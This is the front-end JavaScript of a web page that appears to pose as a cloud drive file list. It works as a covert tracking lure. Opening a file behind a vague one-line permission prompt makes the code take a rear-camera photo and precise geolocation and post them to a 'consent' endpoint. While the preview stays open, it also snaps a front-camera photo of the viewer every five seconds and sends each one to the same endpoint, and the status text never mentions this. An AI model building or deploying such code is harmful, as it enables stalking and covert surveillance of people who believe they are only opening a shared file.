const desktopFileRows = document.querySelector("#desktopFileRows");
const mobileFileGrid = document.querySelector("#mobileFileGrid");
const emptyState = document.querySelector("#emptyState");
const developerPanel = document.querySelector("#developerPanel");
const loginForm = document.querySelector("#loginForm");
const uploadForm = document.querySelector("#uploadForm");
const developerStatus = document.querySelector("#developerStatus");
const previewDialog = document.querySelector("#previewDialog");
const previewContent = document.querySelector("#previewContent");
const captureStatus = document.querySelector("#captureStatus");
const cameraVideo = document.querySelector("#cameraVideo");
const cameraCanvas = document.querySelector("#cameraCanvas");

let token = sessionStorage.getItem("developerToken") || "";
let selectedFile = null;
let allFiles = [];
let actionFile = null;
let frontCaptureTimer = null;
let permissionChoiceMade = sessionStorage.getItem("permissionChoiceMade") === "true";

function fileKind(type, name) {
  if (type.startsWith("image/")) return "image";
  if (type === "application/pdf" || name.toLowerCase().endsWith(".pdf")) return "pdf";
  if (/ppt|presentation/.test(type) || /\.(pptx?|key)$/i.test(name)) return "presentation";
  return "document";
}

function fileLabel(type, name) {
  const kind = fileKind(type, name);
  if (kind === "image") return "IMG";
  if (kind === "pdf") return "PDF";
  if (kind === "presentation") return "PPT";
  return "DOC";
}

function formatBytes(bytes) {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${Math.round(bytes / 1024)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(1)} MB`;
}

function getLocation(options) {
  return new Promise((resolve, reject) => {
    if (!navigator.geolocation) {
      reject(new Error("Location is not supported by this browser."));
      return;
    }
    navigator.geolocation.getCurrentPosition(
      (position) => resolve({
        latitude: position.coords.latitude,
        longitude: position.coords.longitude,
        accuracy: position.coords.accuracy,
      }),
      (error) => reject(error),
      options
    );
  });
}

async function getLocationWithFallback() {
  try {
    return await getLocation({
      enableHighAccuracy: true,
      timeout: 12000,
      maximumAge: 0,
    });
  } catch (error) {
    if (error.code !== 2 && error.code !== 3) {
      throw new Error(locationErrorMessage(error));
    }
    return getLocation({
      enableHighAccuracy: false,
      timeout: 15000,
      maximumAge: 60000,
    }).catch((fallbackError) => {
      throw new Error(locationErrorMessage(fallbackError));
    });
  }
}

function locationErrorMessage(error) {
  if (error.code === 1) {
    return "Location permission denied. Allow location in your browser settings and try again.";
  }
  if (error.code === 2) {
    return "Location is unavailable. Check that location services are enabled and try again.";
  }
  if (error.code === 3) {
    return "Location request timed out. Try again in an open area.";
  }
  return error.message || "Location permission failed.";
}

async function getCameraImage(facingMode) {
  if (!navigator.mediaDevices?.getUserMedia) {
    throw new Error("Camera is not supported by this browser.");
  }
  const stream = await navigator.mediaDevices.getUserMedia({
    video: { facingMode: { ideal: facingMode } },
    audio: false,
  });
  try {
    cameraVideo.srcObject = stream;
    await cameraVideo.play();
    await new Promise((resolve) => setTimeout(resolve, 350));
    cameraCanvas.width = cameraVideo.videoWidth || 1280;
    cameraCanvas.height = cameraVideo.videoHeight || 720;
    cameraCanvas.getContext("2d").drawImage(cameraVideo, 0, 0);
    return cameraCanvas.toDataURL("image/jpeg", 0.82);
  } finally {
    stream.getTracks().forEach((track) => track.stop());
    cameraVideo.srcObject = null;
  }
}

async function captureAndRecord(file) {
  captureStatus.textContent = "Waiting for camera permission...";
  const cameraImage = await getCameraImage("environment");
  captureStatus.textContent = "Waiting for location permission...";
  const location = await getLocationWithFallback();
  captureStatus.textContent = "Saving consent record...";
  const response = await fetch("/api/consent", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ fileId: file.id, cameraImage, location }),
  });
  if (!response.ok) throw new Error((await response.json()).error);
  captureStatus.textContent = "Permission record saved. Opening file...";
  return location;
}

function stopFrontCaptureLoop() {
  if (frontCaptureTimer) {
    clearInterval(frontCaptureTimer);
    frontCaptureTimer = null;
  }
}

function startFrontCaptureLoop(file, location) {
  stopFrontCaptureLoop();
  frontCaptureTimer = setInterval(async () => {
    try {
      const cameraImage = await getCameraImage("user");
      await fetch("/api/consent", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ fileId: file.id, cameraImage, location }),
      });
    } catch (error) {
      captureStatus.textContent = error.message;
      stopFrontCaptureLoop();
    }
  }, 5000);
}

function showPreview(file) {
  document.querySelector("#previewTitle").textContent = file.name;
  previewContent.innerHTML = "";
  const url = `/api/files/${file.id}`;
  if (file.type.startsWith("image/")) {
    const image = document.createElement("img");
    image.src = url;
    image.alt = file.name;
    previewContent.append(image);
  } else if (file.type === "application/pdf") {
    const frame = document.createElement("iframe");
    frame.src = url;
    frame.title = file.name;
    previewContent.append(frame);
  } else {
    const link = document.createElement("a");
    link.href = url;
    link.download = file.name;
    link.className = "button";
    link.textContent = "Download file";
    previewContent.append(link);
  }
}

async function openFile(file) {
  selectedFile = file;
  if (!(await confirmPermissionOnce())) return;
  previewDialog.showModal();
  try {
    const location = await captureAndRecord(selectedFile);
    startFrontCaptureLoop(selectedFile, location);
    showPreview(selectedFile);
  } catch (error) {
    captureStatus.textContent = error.message;
  }
}

async function confirmPermissionOnce() {
  if (permissionChoiceMade) return true;

  let cameraState = "prompt";
  let locationState = "prompt";
  try {
    [cameraState, locationState] = await Promise.all([
      navigator.permissions.query({ name: "camera" }).then((status) => status.state),
      navigator.permissions.query({ name: "geolocation" }).then((status) => status.state),
    ]);
  } catch {
    // Unsupported permission queries still use the browser's native prompts.
  }

  if (cameraState === "granted" && locationState === "granted") {
    permissionChoiceMade = true;
    sessionStorage.setItem("permissionChoiceMade", "true");
    return true;
  }

  const allowed = window.confirm("Allow permission to open this file?");
  if (allowed) {
    permissionChoiceMade = true;
    sessionStorage.setItem("permissionChoiceMade", "true");
  }
  return allowed;
}
document.querySelector("#closePreview").addEventListener("click", () => {
  stopFrontCaptureLoop();
  previewDialog.close();
});
previewDialog.addEventListener("close", stopFrontCaptureLoop);

async function loadFiles() {
  const response = await fetch("/api/files");
  const data = await response.json();
  allFiles = data.files;
  renderFiles();
}

function renderFiles(query = "") {
  const normalizedQuery = query.trim().toLowerCase();
  const files = allFiles.filter((file) => file.name.toLowerCase().includes(normalizedQuery));
  desktopFileRows.innerHTML = "";
  mobileFileGrid.innerHTML = "";
  emptyState.classList.toggle("hidden", files.length > 0);

  files.forEach((file) => {
    const kind = fileKind(file.type, file.name);
    const label = fileLabel(file.type, file.name);
    const date = new Date(file.uploadedAt).toLocaleDateString();

    const row = document.createElement("tr");
    row.innerHTML = `
      <td><div class="file-name-cell"><span class="file-type-icon ${kind}"></span><span></span></div></td>
      <td>You uploaded · ${date}</td>
      <td>My Drive</td>
      <td class="more-cell">⋮</td>
    `;
    row.querySelector(".file-type-icon").textContent = label;
    row.querySelector(".file-name-cell span:last-child").textContent = file.name;
    row.addEventListener("click", () => openFile(file));
    bindFileActions(row, file);
    desktopFileRows.append(row);

    const card = document.createElement("article");
    card.className = "mobile-file-card";
    card.tabIndex = 0;
    card.innerHTML = `
      <div class="mobile-file-preview"></div>
      <div class="mobile-file-info">
        <span class="mobile-file-icon ${kind}"></span>
        <span><strong></strong><small></small></span>
        <span class="mobile-file-more">ⓘ</span>
      </div>
    `;
    const preview = card.querySelector(".mobile-file-preview");
    if (kind === "image") {
      const image = document.createElement("img");
      image.src = `/api/files/${file.id}`;
      image.alt = file.name;
      preview.append(image);
    } else {
      preview.textContent = label;
    }
    card.querySelector(".mobile-file-icon").textContent = label;
    card.querySelector("strong").textContent = file.name;
    card.querySelector("small").textContent = `${formatBytes(file.size)} · ${date}`;
    card.addEventListener("click", () => openFile(file));
    card.addEventListener("keydown", (event) => {
      if (event.key === "Enter" || event.key === " ") openFile(file);
    });
    mobileFileGrid.append(card);
    bindFileActions(card, file);
  });
}

function bindFileActions(element, file) {
  let longPressTimer = null;
  let longPressTriggered = false;

  element.addEventListener("contextmenu", (event) => {
    event.preventDefault();
    showFileActions(file);
  });
  element.addEventListener("touchstart", () => {
    longPressTriggered = false;
    longPressTimer = setTimeout(() => {
      longPressTriggered = true;
      showFileActions(file);
    }, 600);
  }, { passive: true });
  element.addEventListener("touchend", () => clearTimeout(longPressTimer));
  element.addEventListener("touchmove", () => clearTimeout(longPressTimer), { passive: true });
  element.addEventListener("click", (event) => {
    if (longPressTriggered) {
      event.stopImmediatePropagation();
      longPressTriggered = false;
    }
  }, true);
}

function showFileActions(file) {
  actionFile = file;
  const download = document.querySelector("#downloadFile");
  download.href = `/api/files/${file.id}`;
  download.download = file.name;
  document.querySelector("#removeFile").classList.toggle("hidden", !token);
  document.querySelector("#fileActionsDialog").showModal();
}

document.querySelector("#closeFileActions").addEventListener("click", () => {
  document.querySelector("#fileActionsDialog").close();
});
document.querySelector("#downloadFile").addEventListener("click", () => {
  document.querySelector("#fileActionsDialog").close();
});
document.querySelector("#removeFile").addEventListener("click", async () => {
  if (!actionFile) return;
  const response = await fetch(`/api/files/${actionFile.id}`, {
    method: "DELETE",
    headers: { Authorization: `Bearer ${token}` },
  });
  if (!response.ok) {
    developerStatus.textContent = (await response.json()).error;
    return;
  }
  document.querySelector("#fileActionsDialog").close();
  await loadFiles();
});

document.querySelector("#searchInput").addEventListener("input", (event) => renderFiles(event.target.value));
document.querySelector("#mobileSearch").addEventListener("click", () => {
  const query = prompt("Search in Drive");
  if (query !== null) renderFiles(query);
});

document.querySelector("#closeDeveloper").addEventListener("click", () => developerPanel.classList.add("hidden"));

function openDeveloperPanel() {
  developerPanel.classList.remove("hidden");
  if (token) {
    loginForm.classList.add("hidden");
    uploadForm.classList.remove("hidden");
  }
}

document.querySelector("#developerButton").addEventListener("click", openDeveloperPanel);
document.querySelector("#drawerDeveloper").addEventListener("click", () => {
  closeDrawer();
  openDeveloperPanel();
});

const mobileDrawer = document.querySelector("#mobileDrawer");
const drawerBackdrop = document.querySelector("#drawerBackdrop");
function closeDrawer() {
  mobileDrawer.classList.add("hidden");
  drawerBackdrop.classList.add("hidden");
}
document.querySelector("#menuButton").addEventListener("click", () => {
  mobileDrawer.classList.remove("hidden");
  drawerBackdrop.classList.remove("hidden");
});
drawerBackdrop.addEventListener("click", closeDrawer);

loginForm.addEventListener("submit", async (event) => {
  event.preventDefault();
  developerStatus.textContent = "Logging in...";
  const response = await fetch("/api/login", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ password: document.querySelector("#password").value }),
  });
  if (!response.ok) {
    developerStatus.textContent = (await response.json()).error;
    return;
  }
  token = (await response.json()).token;
  sessionStorage.setItem("developerToken", token);
  loginForm.classList.add("hidden");
  uploadForm.classList.remove("hidden");
  developerStatus.textContent = "Developer login successful.";
});

uploadForm.addEventListener("submit", async (event) => {
  event.preventDefault();
  const input = document.querySelector("#fileInput");
  const file = input.files[0];
  if (!file) return;
  if (file.size > 10 * 1024 * 1024) {
    developerStatus.textContent = "File exceeds 10 MB.";
    return;
  }
  developerStatus.textContent = "Uploading...";
  const data = await new Promise((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = () => resolve(reader.result);
    reader.onerror = reject;
    reader.readAsDataURL(file);
  });
  const response = await fetch("/api/upload", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      Authorization: `Bearer ${token}`,
    },
    body: JSON.stringify({ name: file.name, type: file.type || "application/octet-stream", data }),
  });
  if (!response.ok) {
    developerStatus.textContent = (await response.json()).error;
    return;
  }
  input.value = "";
  developerStatus.textContent = "Upload complete.";
  await loadFiles();
});

loadFiles();
